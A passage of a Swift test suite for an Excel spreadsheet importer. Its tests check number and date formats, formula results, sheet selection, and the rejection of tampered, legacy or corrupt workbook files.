        let excel = try SpreadsheetFile(data: workbookWithIndex(named: "Índice", sheets: count) { "'Folha \($0)'!A1" })
        #expect(excel.sheets.count == count + 1 && excel.suggestedSheet.name == "Índice")
        // Com as outras todas ocultas, o resumo é o que há para abrir.
        let alone = try SpreadsheetFile(
            data: workbookWithIndex(named: "Resumo", sheets: count, hidesOthers: true) { "'Folha \($0)'!R1C1" })
        #expect(alone.suggestedSheet.name == "Resumo")
    }

    @Test("Um índice da pessoa com ligações no jeito antigo fica, se a folha tem números ou contas", arguments: ["<v>7</v>", "<f>1+1</f>"])
    func indexWithValuesIsKept(cell: String) throws {
        let office = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
        let data = try workbook(
            "",
            extra: [
                "xl/workbook.xml":
                    "<workbook xmlns:r=\"\(office)\"><sheets><sheet name=\"Meu\" r:id=\"a\"/><sheet name=\"B\" r:id=\"b\"/></sheets></workbook>",
                "xl/_rels/workbook.xml.rels": "<Relationships><Relationship Id=\"a\" Type=\"\(office)/worksheet\" Target=\"a.xml\"/>"
                    + "<Relationship Id=\"b\" Type=\"\(office)/worksheet\" Target=\"b.xml\"/></Relationships>",
                "xl/a.xml": "<worksheet><sheetData><row><c>\(cell)</c></row></sheetData>"
                    + "<hyperlinks><hyperlink ref=\"A1\" location=\"'B'!R1C1\"/></hyperlinks></worksheet>",
                "xl/b.xml": "<worksheet><sheetData><row><c><v>1</v></c></row></sheetData></worksheet>",
            ])
        #expect(try SpreadsheetFile(data: data).sheets.map(\.name) == ["Meu", "B"])
    }

    @Test("Número com máscara de zeros é um código e mostra os zeros da frente; textos repetidos chegam limpos")
    func zeroMaskAndSharedText() throws {
        #expect(CellFormat(code: "00000") == .code(digits: 5) && CellFormat(code: "0") == .number(.init(decimals: 0)))
        let styles = """
            <styleSheet><numFmts><numFmt numFmtId="200" formatCode="00000"/></numFmts>
            <cellXfs><xf numFmtId="0"/><xf numFmtId="200"/><xf numFmtId="200"/></cellXfs></styleSheet>
            """
        let rows = """
            <row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c></row>
            <row r="2"><c r="A2" s="1"><v>7</v></c><c r="B2"><v>2</v></c></row>
            <row r="3"><c r="A3" s="2"><v>1310</v></c><c r="B3"><v>3</v></c></row>
            <row r="4"><c r="A4" s="2"><v>1234567</v></c><c r="B4"><v>4</v></c></row>
            """
        let shared = "<sst><si><t> CEP_x000D_ </t></si><si><t>N</t></si></sst>"
        let table = try read(workbook(rows, extra: ["xl/styles.xml": styles, "xl/s.xml": shared])).table
        #expect(table.columns.map(\.name) == ["CEP", "N"] && table.columns.map(\.kind) == [.text, .number])
        #expect(table.rows.map(\.[0]) == [.text("00007"), .text("01310"), .text("1234567")])
        let full = rows.replacing("<v>7</v>", with: "<v>10007</v>").replacing("<v>1310</v>", with: "<v>11310</v>")
        let numeric = try read(workbook(full, extra: ["xl/styles.xml": styles, "xl/s.xml": shared])).table
        #expect(numeric.columns.map(\.kind) == [.number, .number] && numeric.rows[0][0] == .number(10_007))
    }

    @Test("Formatos do Excel: data, hora, porcentagem, moeda, milhar e texto entre aspas que parece data")
    func numberFormats() {
        typealias Format = TableSnapshot.NumberFormat
        let cases: [(code: String, format: CellFormat)] = [
            ("General", .number(.init())), ("0", .number(.init(decimals: 0))),
            ("#,##0.00", .number(.init(decimals: 2, usesGrouping: true))),
            ("0.0%", .number(.init(style: .percent, decimals: 1))), ("dd/mm/yyyy", .date), ("[$-416]d mmm yyyy;@", .date),
            ("mmm/yy", .date),
            ("h:mm", .time(isElapsed: false)), ("[h]:mm:ss", .time(isElapsed: true)),
            (
                "_-\"R$\"\\ * #,##0.00_-;-\"R$\"\\ * #,##0.00_-",
                .number(.init(style: .currency, decimals: 2, usesGrouping: true, currencyCode: "BRL"))
            ),
            ("[$€-407] #,##0", .number(.init(style: .currency, decimals: 0, usesGrouping: true, currencyCode: "EUR"))),
            ("0.0\" dias\"", .number(.init(decimals: 1))), ("[Red]0;[Blue]-0", .number(.init(decimals: 0))), ("# ?/?", .number(.init())),
            ("0.00E+00", .number(.init())), ("@", .number(.init())),
        ]
        for (code, format) in cases { #expect(CellFormat(code: code) == format, "\(code)") }
        #expect(CellFormat.builtIn[14].map(CellFormat.init(code:)) == .date)
    }

    @Test("Tipos de célula: texto direto, lógico, hora, data antiga e linhas que faltam")
    func cellTypes() throws {
        let styles = """
            <styleSheet><cellStyleXfs><xf numFmtId="14"/></cellStyleXfs>
            <cellXfs><xf numFmtId="0"/><xf numFmtId="14"/><xf numFmtId="20"/></cellXfs></styleSheet>
            """
        let rows = """
            <row r="2"><c r="B2" t="inlineStr"><is><t>Nome</t><rPh><t>ruído</t></rPh></is></c><c r="C2" t="str"><v>Dia</v></c><c t="str"><v>Hora</v></c></row>
            <row r="3"><c r="B3" t="b"><v>1</v></c><c r="C3" s="1"><v>1</v></c><c r="D3" s="2"><v>0.4375</v></c></row>
            <row r="5"><c r="B5" t="s"><v>99</v></c><c r="C5" s="1"><v>61.5</v></c><c r="D5"/></row>
            """
        let table = try read(workbook(rows, extra: ["xl/styles.xml": styles])).table
        #expect(table.columns.map(\.name) == ["Nome", "Dia", "Hora"])
        #expect(table.rows.count == 3 && table.rows[1] == [.empty, .empty, .empty])
        #expect(table.rows[0][1] == day(1900, 1, 1) && table.rows[2][1] == day(1900, 3, 1, hour: 12))
        #expect(table.rows[0][2] == .text("10:30") && table.rows[2][0] == .empty)
    }

    @Test("Fórmula com resultado de texto vazio é célula vazia, e a coluna segue de números; sem resultado gravado, a fórmula aparece")
    func emptyFormulaResults() throws {
        let rows = """
            <row><c t="str"><v>Item</v></c><c t="str"><v>Total</v></c></row>
            <row><c t="str"><v>Pão</v></c><c><f>3*2</f><v>6</v></c></row>
            <row><c t="str"><v>Café</v></c><c t="str"><f>IF(A9="","",1)</f><v></v></c></row>
            <row><c t="str"><v>Leite</v></c><c t="str"><f>IF(A9="","",1)</f><v/></c></row>
            """
        let table = try read(workbook(rows)).table
        #expect(table.columns.map(\.kind) == [.text, .number])
        #expect(table.rows.map { $0[1] } == [.number(6), .empty, .empty])
        // Sem o tipo texto, o `<v>` vazio é o de uma planilha gerada por programa, que ninguém calculou ainda.
        let pending = try read(workbook("<row><c t=\"str\"><v>Pão</v></c><c><f>3*2</f><v></v></c></row>")).table
        #expect(pending.rows == [[.text("Pão"), .text("=3*2")]])
        // E o tipo texto sem `<v>` ainda não tem resultado nenhum.
        let untouched = try read(workbook("<row><c t=\"str\"><v>Pão</v></c><c t=\"str\"><f>UPPER(A1)</f></c></row>")).table
        #expect(untouched.rows == [[.text("Pão"), .text("=UPPER(A1)")]])
        // O ano que ainda não começou, só com contas de resultado vazio, não esconde que a primeira linha é de títulos.
        let years = """
            <row><c t="str"><v>Despesa</v></c><c><v>2025</v></c><c><v>2026</v></c></row>
            <row><c t="str"><v>Luz</v></c><c><v>150</v></c><c t="str"><f>IF(A9="","",1)</f><v></v></c></row>
            """
        #expect(try read(workbook(years)).table.columns.map(\.name) == ["Despesa", "2025", "2026"])
        // Numa lista de anos, uma conta vazia no meio não faz da primeira linha um título.
        let births = """
            <row><c t="str"><v>Ana</v></c><c><v>1990</v></c></row>
            <row><c t="str"><v>Bia</v></c><c><v>1985</v></c></row>
            <row><c t="str"><v>Caio</v></c><c t="str"><f>IF(A9="","",1)</f><v></v></c></row>
            """
        #expect(try read(workbook(births)).table.columns.map(\.name) == ["", ""])
    }

    @Test("Lógico por extenso vale o mesmo que 1 e 0, e a célula lógica vazia continua vazia")
    func spelledOutBooleans() throws {
        let cells = ["<v>1</v>", "<v>true</v>", "<v>0</v>", "<v>false</v>", ""].map { "<c t=\"b\">\($0)</c>" }.joined()
        let values = try read(workbook("<row>\(cells)<c t=\"str\"><v>fim</v></c></row>")).table.rows[0]
        #expect(values[0] == values[1] && values[2] == values[3] && values[0] != values[2] && values[4] == .empty)
    }

    @Test("Base de datas de 1904, do Excel antigo para Mac")
    func macDates() throws {
        let data = try workbook(
            "<row><c t=\"str\"><v>Dia</v></c></row><row><c s=\"0\"><v>0</v></c></row>",
            extra: [
                "xl/styles.xml": "<styleSheet><cellXfs><xf numFmtId=\"14\"/></cellXfs></styleSheet>",
                "xl/workbook.xml":
                    "<workbook xmlns:r=\"r\"><workbookPr date1904=\"1\"/><sheets><sheet name=\"P\" r:id=\"a\"/></sheets></workbook>",
            ])
        #expect(try read(data).table.rows == [[day(1904, 1, 1)]])
    }

    @Test("Endereço distante não gasta memória: a célula isolada na última linha é contada, não alocada")
    func farCells() throws {
        let rows =
            "<row r=\"1\"><c r=\"A1\"><v>1</v></c><c r=\"XFD1\"><v>2</v></c></row><row r=\"1048576\"><c r=\"A1048576\"><v>3</v></c></row>"
        let result = try read(workbook(rows))
        #expect(result.table.columns.count == 50 && result.omittedColumns == 16_334)
        #expect(result.table.rows.count == 1 && result.omittedRows == 1)
    }

    @Test("A repetição de workbookPr numa extensão não desliga a base de 1904")
    func repeatedWorkbookProperties() throws {
        let properties = #"<workbookPr date1904="1"/><extLst><ext><x15:workbookPr xmlns:x15="x" chartTrackingRefBase="1"/></ext></extLst>"#
        let styles = #"<styleSheet><cellXfs><xf numFmtId="14"/></cellXfs></styleSheet>"#
        let data = try workbook(#"<row r="1"><c r="A1" s="0"><v>0</v></c></row>"#, properties: properties, extra: ["xl/styles.xml": styles])
        let file = try SpreadsheetFile(data: data)
        let day = try #require(TableText.date("1904-01-01", dayFirst: true))
        #expect(try file.table(from: file.suggestedSheet).table.rows == [[.date(day)]])
    }

    @Test("A moeda do formato é a do símbolo inteiro, nunca a de um pedaço dele")
    func currencyOfTheFormat() {
        let mexico = Locale(identifier: "es_MX")
        #expect(TableText.currencyCode(inFormat: "R$ #,##0.00", locale: brazil) == "BRL")
        #expect(TableText.currencyCode(inFormat: "AR$#,##0.00", locale: brazil) == nil)
        #expect(TableText.currencyCode(inFormat: "MX$#,##0.00", locale: brazil) == nil)
        #expect(TableText.currencyCode(inFormat: "ARS #,##0.00", locale: brazil) == "ARS")
        #expect(TableText.currencyCode(inFormat: "$#,##0.00", locale: brazil) == "USD")
        #expect(TableText.currencyCode(inFormat: "$#,##0.00", locale: mexico) == "MXN")
        #expect(TableText.number("$ 5", decimalComma: false, locale: mexico)?.format.currencyCode == "MXN")
    }

    @Test("Números impossíveis num arquivo adulterado não derrubam o app: linha, coluna, estilo, casas decimais")
    func tamperedNumbers() throws {
        let rows = """
            <row r="-9223372036854775808"><c r="A5"><v>1</v></c></row><row r="9223372036854775807"><c r="ZZZZZZZZZZZZZZ9"><v>2</v></c>\
            <c r="B1" s="-7"><v>3</v></c><c r="C1" t="s"><v>-1</v></c><c r="D1" t="s"><v>99999999999999999999</v></c></row>
            <row r="1048577"><c r="A1" s="0"><v>1e999</v></c><c r="B1" s="0"><v>4</v></c></row>
            """
        let code = "0." + String(repeating: "0", count: 400)
        let styles =
            "<styleSheet><numFmts><numFmt numFmtId=\"200\" formatCode=\"\(code)\"/></numFmts><cellXfs><xf numFmtId=\"200\"/></cellXfs></styleSheet>"
        let table = try read(workbook(rows, extra: ["xl/styles.xml": styles])).table
        #expect(table.rows.count == 3 && table.columns.count == 2)
        #expect(table.rows[2] == [.text("1e999"), .number(4)])
        #expect(TableSnapshot.text(.number(4), format: .init(decimals: 400), locale: brazil) == "4," + String(repeating: "0", count: 15))
        #expect(TableSnapshot.text(.number(1.5), format: .init(decimals: -3), locale: brazil) == "2")
    }

    @Test("Arquivo antigo ou com senha, do Numbers, que não é planilha, vazio, estragado ou com entidades: cada um com o seu aviso")
    func refusals() throws {
        #expect(throws: TableImportError.protectedOrLegacy) { try SpreadsheetFile(data: Data([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1])) }
        #expect(throws: TableImportError.unreadable) { try SpreadsheetFile(data: Data("não é zip".utf8)) }
        #expect(throws: TableImportError.unreadable) { try SpreadsheetFile(url: URL(fileURLWithPath: "/nao-existe.xlsx")) }
        #expect(throws: TableImportError.empty) { try read(workbook("<row r=\"1\"><c r=\"A1\" s=\"3\"/></row>")) }
        #expect(throws: TableImportError.unreadable) { try read(workbook("<row><c>")) }
        let bomb = "<!DOCTYPE x [<!ENTITY a \"aaaa\">]><worksheet><sheetData><row><c t=\"str\"><v>&a;</v></c></row></sheetData></worksheet>"
        #expect(throws: TableImportError.unreadable) { try read(workbook("", extra: ["xl/p.xml": bomb])) }
        let real = try Data(contentsOf: #require(Bundle.module.url(forResource: "excel", withExtension: "xlsx", subdirectory: "Fixtures")))
        for length in stride(from: 0, to: real.count, by: 997) {
            #expect(throws: TableImportError.self) { try SpreadsheetFile(data: real.prefix(length)) }
        }
        for error in [TableImportError.unreadable, .tooLarge, .empty, .allHidden, .protectedOrLegacy, .numbersDocument] {
            #expect(error.errorDescription?.isEmpty == false)
        }
    }
}
